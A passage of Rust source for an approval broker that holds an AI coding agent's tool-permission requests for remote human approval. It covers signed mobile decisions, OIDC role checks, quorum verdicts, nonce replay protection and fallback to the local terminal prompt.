    pub pending_tickets: usize,
    pub forbidden_socket_op_rejections: u64,
}

#[derive(Debug, Clone)]
enum TicketResolution {
    Pending,
    Decided {
        decision: ApprovalDecision,
        reason: Option<String>,
    },
    Bypassed {
        reason: String,
    },
    Cancelled {
        reason: String,
    },
    Expired,
}

/// What a held hook waits on until its ticket resolves.
type TicketSignal = Arc<(Mutex<()>, Condvar)>;

struct OpenTicket {
    summary: ApprovalTicketSummary,
    deadline: Instant,
    waiter_count: usize,
    resolution: TicketResolution,
    signal: TicketSignal,
}

#[derive(Debug, Clone)]
struct ClosedTicket {
    reason: String,
    closed_seq: u64,
}

#[derive(Default)]
struct TicketBook {
    next_ticket_seq: u64,
    next_closed_seq: u64,
    by_id: HashMap<String, OpenTicket>,
    by_dedup: HashMap<String, String>,
    closed: HashMap<String, ClosedTicket>,
    seen_nonces: HashMap<String, i64>,
}

impl TicketBook {
    fn record_closed(&mut self, ticket_id: String, reason: impl Into<String>) {
        self.next_closed_seq = self.next_closed_seq.saturating_add(1);
        let seq = self.next_closed_seq;
        if self.closed.len() >= MAX_CLOSED_TICKETS && !self.closed.contains_key(&ticket_id) {
            if let Some(oldest) = self
                .closed
                .iter()
                .min_by_key(|(_, entry)| entry.closed_seq)
                .map(|(k, _)| k.clone())
            {
                self.closed.remove(&oldest);
            }
        }
        self.closed.insert(
            ticket_id,
            ClosedTicket {
                reason: reason.into(),
                closed_seq: seq,
            },
        );
    }

    fn prune_nonces(&mut self, now_secs: i64) {
        self.seen_nonces
            .retain(|_, exp| *exp + MAX_CLOCK_SKEW_SECS >= now_secs);
        while self.seen_nonces.len() >= MAX_SEEN_NONCES {
            let Some(oldest) = self
                .seen_nonces
                .iter()
                .min_by_key(|(_, exp)| *exp)
                .map(|(k, _)| k.clone())
            else {
                break;
            };
            self.seen_nonces.remove(&oldest);
        }
    }
}

/* ── ApprovalBroker core ─────────────────────────────────────────────────── */

fn wall_now_secs() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .ok()
        .and_then(|d| i64::try_from(d.as_secs()).ok())
        .unwrap_or(0)
}

/// Single-owner broker managing presence-gated approval tickets and read-only
/// human-issuance verification.
pub struct ApprovalBroker {
    host_id: String,
    mailbox_root: PathBuf,
    human_ledger: Option<Arc<HumanIssuanceLedger>>,
    presence: Arc<dyn PresenceProvider>,
    keys: Arc<TrustedApprovalKeyStore>,
    repo_trust: Arc<dyn RepoTrustChecker>,
    remote_approval_active: AtomicBool,
    hold_ceiling: Duration,
    presence_poll_interval: Duration,
    book: Mutex<TicketBook>,
    forbidden_socket_op_rejections: AtomicU64,
    ticket_opened_tx: tokio::sync::broadcast::Sender<ApprovalTicketSummary>,
}

impl ApprovalBroker {
    pub fn new(
        host_id: impl Into<String>,
        mailbox_root: PathBuf,
        presence: Arc<dyn PresenceProvider>,
        keys: Arc<TrustedApprovalKeyStore>,
    ) -> Self {
        let (ticket_opened_tx, _) = tokio::sync::broadcast::channel(64);
        Self {
            host_id: host_id.into(),
            mailbox_root,
            human_ledger: None,
            presence,
            keys,
            repo_trust: Arc::new(RealRepoTrustChecker),
            remote_approval_active: AtomicBool::new(false),
            hold_ceiling: DEFAULT_HOLD_CEILING,
            presence_poll_interval: DEFAULT_PRESENCE_POLL,
            book: Mutex::new(TicketBook::default()),
            forbidden_socket_op_rejections: AtomicU64::new(0),
            ticket_opened_tx,
        }
    }

    /// Subscribes to newly opened approval tickets so the host relay tunnel can
    /// emit sealed `WakePushFrame` alerts to paired mobile devices.
    pub fn subscribe_ticket_opened(
        &self,
    ) -> tokio::sync::broadcast::Receiver<ApprovalTicketSummary> {
        self.ticket_opened_tx.subscribe()
    }

    #[cfg(test)]
    pub(crate) fn with_repo_trust_checker(mut self, checker: Arc<dyn RepoTrustChecker>) -> Self {
        self.repo_trust = checker;
        self
    }

    // Only the Unix-socket tests build a broker with a ledger.
    #[cfg_attr(not(all(test, unix)), allow(dead_code))]
    pub(crate) fn with_human_ledger(mut self, ledger: Arc<HumanIssuanceLedger>) -> Self {
        self.human_ledger = Some(ledger);
        self
    }

    pub fn with_hold_ceiling(mut self, ceiling: Duration) -> Self {
        self.hold_ceiling = ceiling;
        self
    }

    pub fn with_presence_poll_interval(mut self, interval: Duration) -> Self {
        self.presence_poll_interval = interval.max(Duration::from_millis(5));
        self
    }

    pub fn host_id(&self) -> &str {
        &self.host_id
    }

    pub fn keys(&self) -> &Arc<TrustedApprovalKeyStore> {
        &self.keys
    }

    pub fn set_remote_approval_active(&self, active: bool) {
        let was = self.remote_approval_active.swap(active, Ordering::SeqCst);
        if was && !active {
            self.release_all_holds("remote_disabled");
        }
    }

    pub fn is_remote_approval_active(&self) -> bool {
        self.remote_approval_active.load(Ordering::SeqCst)
    }

    pub fn status(&self) -> BrokerStatus {
        let pending = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .by_id
            .len();
        BrokerStatus {
            host_id: self.host_id.clone(),
            remote_approval_active: self.is_remote_approval_active(),
            presence: self.presence.current_presence(),
            pending_tickets: pending,
            forbidden_socket_op_rejections: self
                .forbidden_socket_op_rejections
                .load(Ordering::Relaxed),
        }
    }

    /// Lists all currently open approval tickets (sorted deterministically by
    /// `issued_at`, then `ticket_id`).
    pub fn pending_tickets(&self) -> Vec<ApprovalTicketSummary> {
        let guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut out: Vec<ApprovalTicketSummary> = guard
            .by_id
            .values()
            .filter(|t| matches!(t.resolution, TicketResolution::Pending))
            .map(|t| {
                let mut summary = t.summary.clone();
                summary.waiter_count = t.waiter_count;
                summary
            })
            .collect();
        out.sort_by(|a, b| {
            a.issued_at
                .cmp(&b.issued_at)
                .then(a.ticket_id.cmp(&b.ticket_id))
        });
        out
    }

    /// In-process only: records a `HumanConfirmed` mailbox issuance in this
    /// owner's memory (NEVER exposed over any socket op).
    pub fn record_human_issuance(
        &self,
        session_id: &str,
        request_id: &str,
        text: &str,
        created_at_ms: u64,
    ) -> u64 {
        self.record_authority_issuance(
            IssuanceKind::HumanConfirmed,
            session_id,
            request_id,
            text,
            created_at_ms,
        )
    }

    /// In-process only: records a `SystemSteward` mailbox issuance in this
    /// owner's memory (NEVER exposed over any socket op).
    pub fn record_steward_issuance(
        &self,
        session_id: &str,
        request_id: &str,
        text: &str,
        created_at_ms: u64,
    ) -> u64 {
        self.record_authority_issuance(
            IssuanceKind::SystemSteward,
            session_id,
            request_id,
            text,
            created_at_ms,
        )
    }

    fn record_authority_issuance(
        &self,
        kind: IssuanceKind,
        session_id: &str,
        request_id: &str,
        text: &str,
        created_at_ms: u64,
    ) -> u64 {
        match &self.human_ledger {
            Some(ledger) => ledger.record_kind_scoped(
                kind,
                &self.mailbox_root,
                session_id,
                request_id,
                text,
                created_at_ms,
            ),
            None => process_human_issuance_ledger().record_kind_scoped(
                kind,
                &self.mailbox_root,
                session_id,
                request_id,
                text,
                created_at_ms,
            ),
        }
    }

    /// Read-only verification for `waylode-hook` `HumanConfirmed` checks.
    pub fn verify_human_issuance(
        &self,
        session_id: &str,
        request_id: &str,
        text_sha256: &str,
    ) -> bool {
        self.verify_authority_issuance(
            IssuanceKind::HumanConfirmed,
            session_id,
            request_id,
            text_sha256,
        )
    }

    /// Read-only verification for `waylode-hook` `SystemSteward` checks.
    pub fn verify_steward_issuance(
        &self,
        session_id: &str,
        request_id: &str,
        text_sha256: &str,
    ) -> bool {
        self.verify_authority_issuance(
            IssuanceKind::SystemSteward,
            session_id,
            request_id,
            text_sha256,
        )
    }

    fn verify_authority_issuance(
        &self,
        kind: IssuanceKind,
        session_id: &str,
        request_id: &str,
        text_sha256: &str,
    ) -> bool {
        match &self.human_ledger {
            Some(ledger) => ledger.verify_kind_scoped(
                kind,
                &self.mailbox_root,
                session_id,
                request_id,
                text_sha256,
            ),
            None => process_human_issuance_ledger().verify_kind_scoped(
                kind,
                &self.mailbox_root,
                session_id,
                request_id,
                text_sha256,
            ),
        }
    }

    /// Immediately releases all open held tickets back to their native terminal
    /// prompts (called when the user returns, on WS `4003` revocation/downgrade,
    /// or when the revocation list goes stale).
    pub fn release_all_holds(&self, reason: &str) {
        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let ids: Vec<String> = guard.by_id.keys().cloned().collect();
        for id in ids {
            if let Some(mut ticket) = guard.by_id.remove(&id) {
                guard.by_dedup.remove(&ticket.summary.dedup_key);
                ticket.resolution = TicketResolution::Bypassed {
                    reason: reason.to_owned(),
                };
                guard.record_closed(id, reason);
                let (lock, cvar) = &*ticket.signal;
                let _sig = lock.lock();
                cvar.notify_all();
            }
        }
    }

    /// Resolves an open ticket from an **in-process** Desktop UI action.
    /// Never reachable from the Unix socket.
    ///
    /// When enterprise quorum enforcement is active on `self.keys`, unauthenticated
    /// single-click local resolution is rejected (`NotApplied` with `quorum_required`)
    /// so enterprise spaces must resolve via [`Self::resolve_quorum`].
    pub fn resolve_in_process(
        &self,
        ticket_id: &str,
        decision: ApprovalDecision,
        reason: Option<String>,
    ) -> ResolveOutcome {
        if self.keys.is_quorum_enforced() {
            return ResolveOutcome {
                ticket_id: ticket_id.to_owned(),
                status: ResolveStatus::NotApplied,
                applied_decision: None,
                reason: Some("quorum_required".to_owned()),
            };
        }
        self.apply_decision(ticket_id, None, decision, reason)
    }

    /// Resolves an open ticket in-process using a JWKS-verified OIDC role
    /// assertion (enforcing `approver`/`admin`/`owner` role and rejecting
    /// self-approval). Refused if multi-approver quorum (`min_approvers > 1`)
    /// is active — callers must use [`Self::resolve_quorum`] for multi-party quorum.
    pub fn resolve_in_process_with_oidc(
        &self,
        ticket_id: &str,
        decision: ApprovalDecision,
        reason: Option<String>,
        oidc_jwt: &str,
    ) -> Result<ResolveOutcome, BrokerError> {
        let now_secs = wall_now_secs();
        let claims = self.keys.verify_oidc_role(oidc_jwt, now_secs)?;
        {
            let guard = self
                .keys
                .inner
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            if let Some(ref policy) = guard.quorum_policy {
                if decision == ApprovalDecision::AllowOnce && policy.min_approvers > 1 {
                    return Err(BrokerError::QuorumNotMet(format!(
                        "single OIDC assertion cannot satisfy min_approvers={}",
                        policy.min_approvers
                    )));
                }
            }
        }
        let requester_sub = {
            let guard = self
                .book
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard
                .by_id
                .get(ticket_id)
                .and_then(|open| open.summary.requester_sub.clone())
        };
        if let Some(ref req_sub) = requester_sub {
            if req_sub.eq_ignore_ascii_case(&claims.sub) {
                return Err(BrokerError::SelfApprovalRejected);
            }
        }
        Ok(self.apply_decision(ticket_id, None, decision, reason))
    }

    /// Resolves an open ticket using an authority-signed consolidated multi-approver
    /// quorum verdict (`waylode-quorum-verdict+jwt`) verified against cached JWKS.
    /// Rejects expired OIDC claims, unauthorized roles, self-approvals, insufficient
    /// quorum, missing WebAuthn step-up, and replayed nonces.
    pub fn resolve_quorum(&self, verdict_jwt: &str) -> Result<ResolveOutcome, BrokerError> {
        let now_secs = wall_now_secs();
        // Peek payload ticket_id only after full JWKS verification; first find matching open ticket
        // by verifying against cached JWKS using the open ticket's bound hash and requester_sub.
        // Extract ticket_id safely via unverified peek ONLY to look up the expected open ticket,
        // then pass the broker's canonical expected values into `verify_quorum_verdict`.
        let candidate_ticket_id = {
            let mut parts = verdict_jwt.trim().split('.');
            let _hdr = parts.next();
            let payload_b64 = parts.next().ok_or_else(|| {
                BrokerError::InvalidSignature("malformed quorum verdict JWS".into())
            })?;
            let payload_bytes = base64::engine::general_purpose::URL_SAFE_NO_PAD
                .decode(payload_b64.as_bytes())
                .map_err(|e| BrokerError::InvalidSignature(format!("invalid JWS payload: {e}")))?;
            let v: Value = serde_json::from_slice(&payload_bytes)
                .map_err(|e| BrokerError::InvalidSignature(format!("invalid JWS JSON: {e}")))?;
            v.get("ticket_id")
                .and_then(Value::as_str)
                .map(str::to_string)
                .ok_or_else(|| {
                    BrokerError::InvalidSignature("quorum verdict missing ticket_id".into())
                })?
        };

        let (expected_hash, requester_sub) = {
            let guard = self
                .book
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            match guard.by_id.get(&candidate_ticket_id) {
                Some(open) => (
                    open.summary.input_sha256.clone(),
                    open.summary.requester_sub.clone(),
                ),
                None => {
                    return Ok(ResolveOutcome {
                        ticket_id: candidate_ticket_id,
                        status: ResolveStatus::NotApplied,
                        applied_decision: None,
                        reason: Some("unknown_ticket".to_owned()),
                    });
                }
            }
        };

        let verified = self.keys.verify_quorum_verdict(
            verdict_jwt,
            &self.host_id,
            &candidate_ticket_id,
            &expected_hash,
            requester_sub.as_deref(),
            now_secs,
        )?;

        {
            let mut guard = self
                .book
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard.prune_nonces(now_secs);
            if guard.seen_nonces.contains_key(&verified.nonce) {
                return Err(BrokerError::NonceReplayed);
            }
            guard
                .seen_nonces
                .insert(verified.nonce.clone(), verified.expires_at);
        }

        Ok(self.apply_decision(
            &verified.ticket_id,
            Some(&verified.input_sha256),
            verified.decision,
            None,
        ))
    }

    /// Resolves an open ticket using a cryptographically verified P-256
    /// hardware-signed mobile decision delegated to `waylode-protocol`
    /// (`DeviceCertificate` + mandatory `RevocationPolicy` + P-256 ECDSA-SHA256)
    /// (Opus P0-3, P0-5, R2, #15, #31).
    pub fn resolve_signed(
        &self,
        signed: &SignedApprovalDecision,
    ) -> Result<ResolveOutcome, BrokerError> {
        let now_secs = wall_now_secs();
        if signed.expires_at.saturating_sub(signed.issued_at) > MAX_DECISION_TTL_SECS {
            return Err(BrokerError::ExpiredOrClockSkew(
                "decision validity window exceeds maximum TTL".into(),
            ));
        }

        // Snapshot expected `input_sha256` from the open ticket (if open) so
        // `verify_approval_decision` binds directly to the broker's canonical hash.
        let expected_hash = {
            let guard = self
                .book
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard
                .by_id
                .get(&signed.ticket_id)
                .map(|open| open.summary.input_sha256.clone())
                .unwrap_or_else(|| signed.input_sha256.clone())
        };

        let verified_decision = self.keys.verify_decision(
            signed,
            &self.host_id,
            &signed.ticket_id,
            &expected_hash,
            now_secs,
        )?;

        // Check replay nonce atomically under the ticket book lock.
        {
            let mut guard = self
                .book
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard.prune_nonces(now_secs);
            if guard.seen_nonces.contains_key(&signed.nonce) {
                return Err(BrokerError::NonceReplayed);
            }
            if let Some(open) = guard.by_id.get(&signed.ticket_id) {
                if !open
                    .summary
                    .input_sha256
                    .eq_ignore_ascii_case(&signed.input_sha256)
                {
                    return Err(BrokerError::InputHashMismatch);
                }
            }
            guard
                .seen_nonces
                .insert(signed.nonce.clone(), signed.expires_at);
        }

        Ok(self.apply_decision(
            &signed.ticket_id,
            Some(&signed.input_sha256),
            verified_decision,
            None,
        ))
    }

    fn apply_decision(
        &self,
        ticket_id: &str,
        expected_hash: Option<&str>,
        decision: ApprovalDecision,
        reason: Option<String>,
    ) -> ResolveOutcome {
        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let Some(open) = guard.by_id.get_mut(ticket_id) else {
            let why = guard
                .closed
                .get(ticket_id)
                .map(|c| c.reason.clone())
                .unwrap_or_else(|| "unknown_ticket".to_owned());
            return ResolveOutcome {
                ticket_id: ticket_id.to_owned(),
                status: ResolveStatus::NotApplied,
                applied_decision: None,
                reason: Some(why),
            };
        };
        if let Some(hash) = expected_hash {
            if !open.summary.input_sha256.eq_ignore_ascii_case(hash) {
                return ResolveOutcome {
                    ticket_id: ticket_id.to_owned(),
                    status: ResolveStatus::NotApplied,
                    applied_decision: None,
                    reason: Some("input_hash_mismatch".to_owned()),
                };
            }
        }
        if !matches!(open.resolution, TicketResolution::Pending) {
            return ResolveOutcome {
                ticket_id: ticket_id.to_owned(),
                status: ResolveStatus::NotApplied,
                applied_decision: None,
                reason: Some("already_resolved".to_owned()),
            };
        }
        open.resolution = TicketResolution::Decided {
            decision,
            reason: reason.clone(),
        };
        let dedup = open.summary.dedup_key.clone();
        let signal = open.signal.clone();
        guard.by_dedup.remove(&dedup);
        guard.record_closed(ticket_id.to_owned(), "already_resolved");
        let (lock, cvar) = &*signal;
        let _sig = lock.lock();
        cvar.notify_all();
        ResolveOutcome {
            ticket_id: ticket_id.to_owned(),
            status: ResolveStatus::Applied,
            applied_decision: Some(decision),
            reason,
        }
    }

    /// Evaluates presence gating + tool allowlist + dedup, and if eligible to
    /// hold, attaches a waiter to the ticket (creating one if absent).
    ///
    /// Returns `Err(HookBrokerReply::Bypass { .. })` immediately (`<1ms`) when
    /// the request should bypass to Claude's native terminal prompt.
    fn register_or_attach(
        &self,
        req: &RegisterApprovalRequest,
    ) -> Result<(String, TicketSignal, Instant), HookBrokerReply> {
        if !self.is_remote_approval_active() {
            return Err(HookBrokerReply::Bypass {
                reason: "remote_inactive".to_owned(),
            });
        }
        if let Err(reason) = self.keys.check_remote_readiness(wall_now_secs()) {
            return Err(HookBrokerReply::Bypass {
                reason: reason.to_owned(),
            });
        }
        if !self.repo_trust.is_trusted_cwd(&req.cwd) {
            return Err(HookBrokerReply::Bypass {
                reason: "untrusted_repository".to_owned(),
            });
        }
        match self.presence.current_presence() {
            UserPresence::Present => {
                return Err(HookBrokerReply::Bypass {
                    reason: "user_present".to_owned(),
                });
            }
            UserPresence::Unknown => {
                return Err(HookBrokerReply::Bypass {
                    reason: "presence_unknown".to_owned(),
                });
            }
            UserPresence::Away => {}
        }
        if !is_remote_approvable_tool(&req.tool_name) {
            return Err(HookBrokerReply::Bypass {
                reason: "tool_not_allowlisted".to_owned(),
            });
        }
        if req.session_id.trim().is_empty() {
            return Err(HookBrokerReply::Bypass {
                reason: "missing_session_id".to_owned(),
            });
        }

        let Ok(canonical_input) =
            canonical_tool_input_bytes(&req.tool_name, &req.tool_input, &req.cwd)
        else {
            // Fail closed on NonCanonicalNumber / excessive depth -> "approve at desk only".
            return Err(HookBrokerReply::Bypass {
                reason: "non_canonical_tool_input".to_owned(),
            });
        };
        let Ok(input_sha256) = input_sha256_hex(&req.tool_name, &req.tool_input, &req.cwd) else {
            return Err(HookBrokerReply::Bypass {
                reason: "non_canonical_tool_input".to_owned(),
            });
        };
        let dkey = dedup_key(&req.session_id, &input_sha256);

        let wait_duration = req
            .wait_ms
            .map(Duration::from_millis)
            .map_or(self.hold_ceiling, |asked| asked.min(self.hold_ceiling));

        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);

        if let Some(existing_id) = guard.by_dedup.get(&dkey).cloned() {
            if let Some(existing) = guard.by_id.get_mut(&existing_id) {
                if matches!(existing.resolution, TicketResolution::Pending) {
                    existing.waiter_count += 1;
                    return Ok((existing_id, existing.signal.clone(), existing.deadline));
                }
            }
        }

        if guard.by_id.len() >= MAX_OPEN_TICKETS {
            return Err(HookBrokerReply::Bypass {
                reason: "broker_at_capacity".to_owned(),
            });
        }

        guard.next_ticket_seq = guard.next_ticket_seq.saturating_add(1);
        let seq = guard.next_ticket_seq;
        let ticket_id = format!("{}:tkt-{seq}", self.host_id);
        let now_secs = wall_now_secs();
        let expires_at =
            now_secs.saturating_add(i64::try_from(wait_duration.as_secs()).unwrap_or(1740));
        let deadline = Instant::now() + wait_duration;
        let signal = Arc::new((Mutex::new(()), Condvar::new()));

        let summary = ApprovalTicketSummary {
            ticket_id: ticket_id.clone(),
            host_id: self.host_id.clone(),
            session_id: req.session_id.clone(),
            dedup_key: dkey.clone(),
            tool_name: req.tool_name.clone(),
            tool_summary: req.tool_summary.clone(),
            cwd: req.cwd.clone(),
            input_sha256,
            canonical_input,
            waiter_count: 1,
            issued_at: now_secs,
            expires_at,
            requester_sub: req.requester_sub.clone(),
        };

        guard.by_dedup.insert(dkey, ticket_id.clone());
        guard.by_id.insert(
            ticket_id.clone(),
            OpenTicket {
                summary: summary.clone(),
                deadline,
                waiter_count: 1,
                resolution: TicketResolution::Pending,
                signal: signal.clone(),
            },
        );
        drop(guard);
        let _ = self.ticket_opened_tx.send(summary);
        Ok((ticket_id, signal, deadline))
    }

    /// Waits for a registered ticket to resolve, release on user return,
    /// expire, or cancel when `peer_disconnected()` returns `true` (hook EOF).
    fn wait_for_ticket(
        &self,
        ticket_id: &str,
        signal: &TicketSignal,
        deadline: Instant,
        mut peer_disconnected: impl FnMut() -> bool,
    ) -> HookBrokerReply {
        let mut disconnected_by_peer = false;
        let reply = loop {
            if peer_disconnected() {
                disconnected_by_peer = true;
                break HookBrokerReply::Bypass {
                    reason: "local_interrupt".to_owned(),
                };
            }
            if !self.is_remote_approval_active() {
                self.transition_to_bypass(ticket_id, "remote_disabled");
                break HookBrokerReply::Bypass {
                    reason: "remote_disabled".to_owned(),
                };
            }
            if let Err(reason) = self.keys.check_remote_readiness(wall_now_secs()) {
                self.transition_to_bypass(ticket_id, reason);
                break HookBrokerReply::Bypass {
                    reason: reason.to_owned(),
                };
            }
            if self.presence.current_presence() != UserPresence::Away {
                self.transition_to_bypass(ticket_id, "user_returned");
                break HookBrokerReply::Bypass {
                    reason: "user_returned".to_owned(),
                };
            }
            if let Some(reply) = self.poll_ticket_state(ticket_id) {
                break reply;
            }
            let now = Instant::now();
            if now >= deadline {
                self.transition_to_expired(ticket_id);
                break HookBrokerReply::Bypass {
                    reason: "hold_timeout".to_owned(),
                };
            }
            let slice = self.presence_poll_interval.min(deadline - now);
            let (lock, cvar) = &**signal;
            let guard = lock
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            let _ = cvar.wait_timeout(guard, slice);
        };
        self.detach_waiter(ticket_id, disconnected_by_peer);
        reply
    }

    fn poll_ticket_state(&self, ticket_id: &str) -> Option<HookBrokerReply> {
        let guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        match guard.by_id.get(ticket_id) {
            Some(ticket) => match &ticket.resolution {
                TicketResolution::Pending => None,
                TicketResolution::Decided { decision, reason } => Some(HookBrokerReply::Decision {
                    ticket_id: ticket_id.to_owned(),
                    decision: *decision,
                    reason: reason.clone(),
                }),
                TicketResolution::Bypassed { reason } => Some(HookBrokerReply::Bypass {
                    reason: reason.clone(),
                }),
                TicketResolution::Cancelled { reason } => Some(HookBrokerReply::Bypass {
                    reason: reason.clone(),
                }),
                TicketResolution::Expired => Some(HookBrokerReply::Bypass {
                    reason: "hold_timeout".to_owned(),
                }),
            },
            None => {
                let reason = guard
                    .closed
                    .get(ticket_id)
                    .map(|c| c.reason.clone())
                    .unwrap_or_else(|| "released".to_owned());
                Some(HookBrokerReply::Bypass { reason })
            }
        }
    }

    fn transition_to_bypass(&self, ticket_id: &str, reason: &str) {
        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if let Some(open) = guard.by_id.get_mut(ticket_id) {
            if matches!(open.resolution, TicketResolution::Pending) {
                open.resolution = TicketResolution::Bypassed {
                    reason: reason.to_owned(),
                };
                let dedup = open.summary.dedup_key.clone();
                let signal = open.signal.clone();
                guard.by_dedup.remove(&dedup);
                guard.record_closed(ticket_id.to_owned(), reason);
                let (lock, cvar) = &*signal;
                let _sig = lock.lock();
                cvar.notify_all();
            }
        }
    }

    fn transition_to_expired(&self, ticket_id: &str) {
        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if let Some(open) = guard.by_id.get_mut(ticket_id) {
            if matches!(open.resolution, TicketResolution::Pending) {
                open.resolution = TicketResolution::Expired;
                let dedup = open.summary.dedup_key.clone();
                let signal = open.signal.clone();
                guard.by_dedup.remove(&dedup);
                guard.record_closed(ticket_id.to_owned(), "expired");
                let (lock, cvar) = &*signal;
                let _sig = lock.lock();
                cvar.notify_all();
            }
        }
    }

    fn detach_waiter(&self, ticket_id: &str, disconnected_by_peer: bool) {
        let mut guard = self
            .book
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let remove = if let Some(open) = guard.by_id.get_mut(ticket_id) {
            open.waiter_count = open.waiter_count.saturating_sub(1);
            if open.waiter_count == 0 {
                if disconnected_by_peer && matches!(open.resolution, TicketResolution::Pending) {
                    open.resolution = TicketResolution::Cancelled {
                        reason: "ticket_cancelled".to_owned(),
                    };
                    let dedup = open.summary.dedup_key.clone();
                    guard.by_dedup.remove(&dedup);
                    guard.record_closed(ticket_id.to_owned(), "ticket_cancelled");
                }
                true
            } else {
                false
            }
        } else {
            false
        };
        if remove {
            if let Some(removed) = guard.by_id.remove(ticket_id) {
                guard.by_dedup.remove(&removed.summary.dedup_key);
            }
        }
    }

    /// Direct in-process registration + wait (used by tests without socket I/O).
    pub fn register_and_wait_in_process(
        &self,
        req: &RegisterApprovalRequest,
        peer_disconnected: impl FnMut() -> bool,
    ) -> HookBrokerReply {
        match self.register_or_attach(req) {
            Ok((ticket_id, signal, deadline)) => {
                self.wait_for_ticket(&ticket_id, &signal, deadline, peer_disconnected)
            }
            Err(bypass) => bypass,
        }
    }
}

/* ── Unix socket listener & client ───────────────────────────────────────── */

#[cfg(unix)]
pub struct ApprovalBrokerServer {
    path: PathBuf,
    stop: Arc<AtomicBool>,
    wake: Arc<crate::local_socket::Wake>,
    handle: Option<std::thread::JoinHandle<()>>,
}

#[cfg(unix)]
impl ApprovalBrokerServer {
    /// Binds `path` (`0600` inside `0700`, `peer_uid` verified on every
    /// connection) and serves `broker` until dropped or stopped.
    pub fn bind_and_start(path: PathBuf, broker: Arc<ApprovalBroker>) -> Result<Self, String> {
        let listener = crate::local_socket::bind_private(&path, "approval broker socket")?;
        let wake = Arc::new(
            crate::local_socket::Wake::new()
                .map_err(|e| format!("could not create approval broker wake pipe: {e}"))?,
        );
        let stop = Arc::new(AtomicBool::new(false));
        let stop_bg = stop.clone();
        let wake_bg = wake.clone();
        let path_bg = path.clone();

        let handle = crate::supervisor::spawn_once(
            "gitpulse-approval-broker",
            "approval broker accept",
            move || {
                accept_loop(listener, broker, stop_bg, wake_bg);
                let _ = std::fs::remove_file(&path_bg);
            },
        )
        .map_err(|e| format!("could not spawn approval broker accept thread: {e}"))?;

        Ok(Self {
            path,
            stop,
            wake,
            handle: Some(handle),
        })
    }

    pub fn path(&self) -> &Path {
        &self.path
    }

    pub fn shutdown(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        self.wake.notify();
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
        let _ = std::fs::remove_file(&self.path);
    }
}

#[cfg(unix)]
impl Drop for ApprovalBrokerServer {
    fn drop(&mut self) {
        self.shutdown();
    }
}

#[cfg(unix)]
fn accept_loop(
    listener: std::os::unix::net::UnixListener,
    broker: Arc<ApprovalBroker>,
    stop: Arc<AtomicBool>,
    wake: Arc<crate::local_socket::Wake>,
) {
    use std::os::unix::io::AsRawFd;
    // SAFETY: `getuid` has no preconditions and cannot fail.
    let own_uid = unsafe { libc::getuid() };
    loop {
        if stop.load(Ordering::SeqCst) {
            break;
        }
        let ready =
            crate::local_socket::wait_readable_or_woken(listener.as_raw_fd(), wake.reader_fd());
        if ready.woken {
            wake.drain();
        }
        if stop.load(Ordering::SeqCst) {
            break;
        }
        if !ready.listener {
            continue;
        }
        match crate::procguard::with_inheritance_lock(|| listener.accept()) {
            Ok((stream, _)) => {
                if crate::local_socket::peer_uid(&stream) != Some(own_uid) {
                    continue;
                }
                let broker_conn = broker.clone();
                let _ = crate::supervisor::spawn_one_of_many(
                    "gitpulse-approval-conn",
                    "approval broker connection",
                    move || handle_connection(stream, broker_conn),
                );
            }
            Err(e)
                if matches!(
                    e.kind(),
                    std::io::ErrorKind::WouldBlock | std::io::ErrorKind::Interrupted
                ) => {}
            Err(e) => {
                log::warn!(target: "alerts", "approval broker accept failed: {e}");
                std::thread::sleep(Duration::from_millis(25));
            }
        }
    }
    broker.release_all_holds("broker_shutdown");
}

#[cfg(unix)]
fn read_json_line(
    stream: &mut std::os::unix::net::UnixStream,
    timeout: Duration,
) -> Result<Vec<u8>, String> {
    use std::io::Read;
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(timeout));
    let mut buf = Vec::with_capacity(512);
    let mut byte = [0u8; 1];
    loop {
        match stream.read(&mut byte) {
            Ok(0) => break,
            Ok(_) => {
                if byte[0] == b'\n' {
                    break;
                }
                buf.push(byte[0]);
                if buf.len() > MAX_SOCKET_FRAME_BYTES {
                    return Err("oversized".into());
                }
            }
            Err(e) => return Err(format!("read failed: {e}")),
        }
    }
    Ok(buf)
}

#[cfg(unix)]
fn write_json_line(stream: &mut std::os::unix::net::UnixStream, value: &Value) {
    use std::io::Write;
    let mut line = serde_json::to_string(value).unwrap_or_else(|_| "{\"ok\":false}".to_owned());
    line.push('\n');
    let _ = stream.set_write_timeout(Some(Duration::from_secs(2)));
    let _ = stream.write_all(line.as_bytes());
    let _ = stream.flush();
}

#[cfg(unix)]
fn handle_connection(mut stream: std::os::unix::net::UnixStream, broker: Arc<ApprovalBroker>) {
    let raw = match read_json_line(&mut stream, Duration::from_secs(2)) {
        Ok(bytes) if !bytes.is_empty() => bytes,
        _ => return,
    };
    let parsed: Value = match serde_json::from_slice::<Value>(&raw) {
        Ok(v) if v.is_object() => v,
        _ => {
            write_json_line(
                &mut stream,
                &json!({"ok": false, "error": "malformed_json"}),
            );
            return;
        }
    };
    let op = parsed.get("op").and_then(Value::as_str).unwrap_or_default();
    match op {
        "register_or_attach" => {
            let req: RegisterApprovalRequest =
                match serde_json::from_value(parsed.get("request").cloned().unwrap_or(Value::Null))
                {
                    Ok(r) => r,
                    Err(_) => {
                        write_json_line(
